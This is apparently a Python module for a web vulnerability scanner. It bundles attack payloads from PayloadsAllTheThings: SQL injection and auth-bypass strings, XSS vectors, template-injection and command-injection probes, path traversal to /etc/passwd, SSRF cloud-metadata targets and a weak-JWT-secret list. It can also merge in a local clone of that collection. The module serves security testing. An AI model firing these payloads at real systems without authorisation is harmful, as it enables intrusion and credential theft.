"""Curated payload library distilled from PayloadsAllTheThings (MIT).

PayloadsAllTheThings: https://github.com/swisskyrepo/PayloadsAllTheThings

The built-in sets are small, attribution-safe subsets chosen for the active
checks. When a local PayloadsAllTheThings clone is available (OMBH_PAYLOADS_DIR
or a sibling checkout), its Intruder wordlists are merged in automatically.
"""

from __future__ import annotations

import os
from dataclasses import dataclass
from pathlib import Path

PATR_URL = "https://github.com/swisskyrepo/PayloadsAllTheThings"
PATR_MARKERS = ("SQL Injection", "Command Injection", "Directory Traversal")


@dataclass(frozen=True)
class PayloadCategory:
    key: str
    title: str
    description: str
    payloads: tuple[str, ...]
    source: str


_BUNDLED: dict[str, PayloadCategory] = {
    "sqli.error": PayloadCategory(
        key="sqli.error",
        title="SQL injection — error based",
        description="Syntax-breaking and error-forcing payloads across MySQL, PostgreSQL, MSSQL, Oracle and SQLite.",
        source="SQL Injection/Intruder/Generic_ErrorBased.txt, Sqli_Polyglots.txt",
        payloads=(
            "'",
            '"',
            "')",
            "'\"",
            "';",
            "'--",
            "'#",
            "')-- -",
            "' AND 1=1-- -",
            "' AND 1=2-- -",
            "1' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))-- -",
            "' AND 1=CONVERT(int,@@version)-- -",
            "' UNION SELECT NULL-- -",
            "admin'-- -",
        ),
    ),
    "sqli.time": PayloadCategory(
        key="sqli.time",
        title="SQL injection — time based",
        description="Sleep/WAITFOR delays for MySQL, PostgreSQL and MSSQL.",
        source="SQL Injection/Intruder/Generic_TimeBased.txt, FUZZDB_MySQL-WHERE_Time.txt",
        payloads=(
            "' AND SLEEP(5)-- -",
            "' OR SLEEP(5)#",
            "'||pg_sleep(5)-- -",
            "'; SELECT pg_sleep(5)-- -",
            "'; WAITFOR DELAY '0:0:5'-- -",
            "1) AND SLEEP(5)-- -",
        ),
    ),
    "sqli.auth_bypass": PayloadCategory(
        key="sqli.auth_bypass",
        title="SQL injection — auth bypass",
        description="Classic login-bypass tautologies and comment truncation payloads.",
        source="SQL Injection/Intruder/Auth_Bypass.txt, Auth_Bypass2.txt",
        payloads=(
            "' OR '1'='1' -- -",
            "admin'--",
            "admin' #",
            "' OR 1=1#",
            "') OR ('1'='1",
            "\" OR \"\"=\"",
            "admin' OR '1'='1",
            "' OR ''='",
        ),
    ),
    "xss": PayloadCategory(
        key="xss",
        title="Cross-site scripting — reflected",
        description="Common script, event-handler and attribute-breakout XSS vectors.",
        source="XSS Injection/Intruders/xss_payloads_quick.txt, IntrudersXSS.txt",
        payloads=(
            'ombh"><svg/onload=alert(1)>',
            '"><script>alert(1)</script>',
            "<script>alert(1)</script>",
            "'><img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            '" onmouseover="alert(1)',
            "<body onload=alert(1)>",
            "'-alert(1)-'",
        ),
    ),
    "ssti": PayloadCategory(
        key="ssti",
        title="Server-side template injection",
        description="Arithmetic probes for Jinja2/Twig, JSP EL, ERB, Freemarker, Thymeleaf and Razor.",
        source="Server Side Template Injection/Intruder/ssti.fuzz",
        payloads=(
            "{{7*7}}",
            "${7*7}",
            "<%= 7*7 %>",
            "#{7*7}",
            "${{7*7}}",
            "{{7*'7'}}",
            "@(7*7)",
            "{{= 7*7 }}",
            "#{ 7 * 7 }",
            "${7*'7'}",
        ),
    ),
    "cmdi": PayloadCategory(
        key="cmdi",
        title="Command injection — time based",
        description="Unix shell separators and substitution probes (sleep 3).",
        source="Command Injection/Intruder/command-execution-unix.txt",
        payloads=(
            "; sleep 3",
            "$(sleep 3)",
            "| sleep 3",
            "&& sleep 3",
            "|| sleep 3",
            "`sleep 3`",
        ),
    ),
    "path_traversal": PayloadCategory(
        key="path_traversal",
        title="Path traversal / LFI",
        description="Dotdot and encoded traversal sequences for Unix and Windows targets.",
        source="Directory Traversal/Intruder/directory_traversal.txt, deep_traversal.txt",
        payloads=(
            "../../../../../../etc/passwd",
            "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
            "....//....//....//....//etc/passwd",
            "..\\..\\..\\..\\windows\\win.ini",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%252f..%252f..%252f..%252fetc%252fpasswd",
            "/etc/passwd",
            ".../...//.../...//etc/passwd",
            "..%5c..%5c..%5cwindows%5cwin.ini",
        ),
    ),
    "ldap": PayloadCategory(
        key="ldap",
        title="LDAP injection",
        description="Filter-breaking and wildcard payloads for LDAP search filters.",
        source="LDAP Injection/Intruder/LDAP_FUZZ_SMALL.txt",
        payloads=(
            "*",
            "*)(&",
            "*)(uid=*))(|(uid=*",
            "admin*",
            "admin*)((|userpassword=*)",
            "*()|&'",
            "*(|(objectclass=*))",
            "x' or name()='username' or 'x'='y",
            "*/*",
            "*(|(mail=*))",
        ),
    ),
    "nosql": PayloadCategory(
        key="nosql",
        title="NoSQL injection",
        description="MongoDB operator and JavaScript tautology payloads.",
        source="NoSQL Injection/Intruder/NoSQL.txt, MongoDB.txt",
        payloads=(
            "[$ne]=1",
            "[$gt]=",
            '{"$ne": ""}',
            '{"$gt": ""}',
            "' || '1'=='1",
            "true, $where: '1 == 1'",
            "' && this.password.match(/.*/)//+%00",
            "';return 'a'=='a' && ''=='",
        ),
    ),
    "crlf": PayloadCategory(
        key="crlf",
        title="CRLF / HTTP response splitting",
        description="Encoded and raw CR/LF sequences that inject response headers.",
        source="CRLF Injection/Files/crlfinjection.txt",
        payloads=(
            "\r\nX-Ombh-Injected: ombh-crlf-yes",
            "%0d%0aX-Ombh-Injected: ombh-crlf-yes",
            "%0aX-Ombh-Injected: ombh-crlf-yes",
            "\r\nX-Ombh-Injected:ombh-crlf-yes",
            "%0d%0a%0d%0a<html>ombh</html>",
        ),
    ),
    "open_redirect": PayloadCategory(
        key="open_redirect",
        title="Open redirect",
        description="Scheme-relative, authority-confusion and parser-trick redirect targets.",
        source="Open Redirect/Intruder/Open-Redirect-payloads.txt",
        payloads=(
            "//evil.ombh.invalid/",
            "https://evil.ombh.invalid/",
            "/\\evil.ombh.invalid/",
            "https:evil.ombh.invalid",
            "///evil.ombh.invalid/",
            "https://target.ombh.invalid@evil.ombh.invalid/",
        ),
    ),
    "ssrf": PayloadCategory(
        key="ssrf",
        title="SSRF — internal targets",
        description="Loopback, cloud metadata and alternate-scheme targets for SSRF probes.",
        source="Server Side Request Forgery/README.md, SSRF-Cloud-Instances.md",
        payloads=(
            "http://127.0.0.1/",
            "http://localhost/",
            "http://[::1]/",
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "file:///etc/passwd",
            "gopher://127.0.0.1:6379/_INFO",
            "http://0.0.0.0/",
        ),
    ),
    "jwt.weak_secrets": PayloadCategory(
        key="jwt.weak_secrets",
        title="JWT weak HMAC secrets",
        description="Common HS256/384/512 signing secrets used for offline cracking.",
        source="JSON Web Token/README.md (common secrets)",
        payloads=(
            "secret",
            "password",
            "123456",
            "changeme",
            "jwtsecret",
            "your-256-bit-secret",
            "supersecret",
            "mysecret",
            "key",
            "test",
            "admin",
            "token",
            "qwerty",
            "letmein",
            "secret123",
            "jwt_secret",
            "jwt-secret",
            "secretkey",
            "private",
            "public",
            "1234567890",
            "password123",
            "s3cr3t",
            "changeme123",
            "auth",
            "appsecret",
            "my-secret",
            "super-secret",
            "jwt",
        ),
    ),
    "cors.origins": PayloadCategory(
        key="cors.origins",
        title="CORS — origin probes",
        description="Arbitrary, null and allowlist-prefix/suffix bypass origins.",
        source="CORS Misconfiguration/README.md",
        payloads=(
            "https://evil.ombh.invalid",
            "null",
            "https://evil.ombh.invalid.",
            "http://evil.ombh.invalid",
        ),
    ),
}

EXTERNAL_SOURCES: dict[str, tuple[str, ...]] = {
    "sqli.error": (
        "SQL Injection/Intruder/Generic_ErrorBased.txt",
        "SQL Injection/Intruder/SQLi_Polyglots.txt",
        "SQL Injection/Intruder/Generic_Fuzz.txt",
    ),
    "sqli.time": (
        "SQL Injection/Intruder/Generic_TimeBased.txt",
        "SQL Injection/Intruder/FUZZDB_MySQL-WHERE_Time.txt",
    ),
    "sqli.auth_bypass": (
        "SQL Injection/Intruder/Auth_Bypass.txt",
        "SQL Injection/Intruder/Auth_Bypass2.txt",
    ),
    "xss": (
        "XSS Injection/Intruders/xss_payloads_quick.txt",
        "XSS Injection/Intruders/IntrudersXSS.txt",
    ),
    "ssti": ("Server Side Template Injection/Intruder/ssti.fuzz",),
    "cmdi": (
        "Command Injection/Intruder/command-execution-unix.txt",
        "Command Injection/Intruder/command_exec.txt",
    ),
    "path_traversal": (
        "Directory Traversal/Intruder/directory_traversal.txt",
        "Directory Traversal/Intruder/deep_traversal.txt",
    ),
    "ldap": (
        "LDAP Injection/Intruder/LDAP_FUZZ_SMALL.txt",
        "LDAP Injection/Intruder/LDAP_FUZZ.txt",
    ),
    "nosql": (
        "NoSQL Injection/Intruder/NoSQL.txt",
        "NoSQL Injection/Intruder/MongoDB.txt",
    ),
    "crlf": ("CRLF Injection/Files/crlfinjection.txt",),
    "open_redirect": (
        "Open Redirect/Intruder/Open-Redirect-payloads.txt",
        "Open Redirect/Intruder/openredirects.txt",
    ),
}

_CACHE: dict[str, dict[str, list[str]]] = {}


def default_external_dir() -> Path | None:
    """Locate a local PayloadsAllTheThings checkout, if one exists."""
    candidates: list[Path] = []
    env = os.environ.get("OMBH_PAYLOADS_DIR")
    if env:
        candidates.append(Path(env).expanduser())
    cwd = Path.cwd()
    candidates += [
        cwd,
        cwd / "PayloadsAllTheThings",
        cwd.parent / "PayloadsAllTheThings",
        Path.home() / "PayloadsAllTheThings",
        Path("/opt/PayloadsAllTheThings"),
    ]
    for candidate in candidates:
        try:
            if all((candidate / marker).is_dir() for marker in PATR_MARKERS):
                return candidate
        except OSError:
            continue
    return None


def is_patr_root(path: str | os.PathLike | None) -> bool:
    if path is None:
        return False
    return _is_patr_root(Path(path))


def _is_patr_root(path: Path) -> bool:
    try:
        return all((path / marker).is_dir() for marker in PATR_MARKERS)
    except OSError:
        return False


def load_external_payloads(root: str | os.PathLike | None = None) -> dict[str, list[str]]:
    """Read Intruder wordlists from a local PayloadsAllTheThings clone."""
    base = Path(root) if root is not None else default_external_dir()
    if base is None or not _is_patr_root(base):
        return {}
    cache_key = str(base.resolve())
    if cache_key in _CACHE:
        return _CACHE[cache_key]
    result: dict[str, list[str]] = {}
    for category, rel_paths in EXTERNAL_SOURCES.items():
        items: list[str] = []
        seen: set[str] = set()
        for rel in rel_paths:
            target = base / rel
            if not target.is_file():
                continue
            try:
                text = target.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            for raw in text.splitlines():
                line = raw.rstrip("\r\n")
                if not line.strip() or line in seen:
                    continue
                seen.add(line)
                items.append(line)
        if items:
            result[category] = items
    _CACHE[cache_key] = result
    return result


def list_categories(external_dir: str | os.PathLike | None = None) -> list[PayloadCategory]:
    return [payload_category(key, external_dir=external_dir) for key in _BUNDLED]


def category(key: str) -> PayloadCategory | None:
    return _BUNDLED.get(key)


def payload_category(key: str, external_dir: str | os.PathLike | None = None) -> PayloadCategory:
    base = _BUNDLED.get(key)
    if base is None:
        raise KeyError(f"unknown payload category: {key}")
    merged = get_payloads(key, external_dir=external_dir)
    return PayloadCategory(
        key=base.key,
        title=base.title,
        description=base.description,
        payloads=tuple(merged),
        source=base.source,
    )


def get_payloads(
    key: str,
    limit: int | None = None,
    external_dir: str | os.PathLike | None = None,
    include_external: bool = True,
) -> list[str]:
    base = _BUNDLED.get(key)
    if base is None:
        raise KeyError(f"unknown payload category: {key}")
    items = list(base.payloads)
    if include_external:
        external = load_external_payloads(external_dir).get(key, [])
        if external:
            seen = set(items)
            for item in external:
                if item not in seen:
                    seen.add(item)
                    items.append(item)
    if limit is not None:
        items = items[: max(0, limit)]
    return items


def search(term: str, external_dir: str | os.PathLike | None = None) -> dict[str, list[str]]:
    needle = term.lower()
    hits: dict[str, list[str]] = {}
    for key in _BUNDLED:
        matches = [p for p in get_payloads(key, external_dir=external_dir) if needle in p.lower()]
        if matches:
            hits[key] = matches
    return hits


def corpus_stats(external_dir: str | os.PathLike | None = None) -> dict[str, dict[str, int | bool]]:
    external = load_external_payloads(external_dir)
    stats: dict[str, dict[str, int | bool]] = {}
    for key, cat in _BUNDLED.items():
        ext_items = external.get(key, [])
        total = len(get_payloads(key, external_dir=external_dir))
        stats[key] = {
            "bundled": len(cat.payloads),
            "external": len(ext_items),
            "total": total,
        }
    return stats
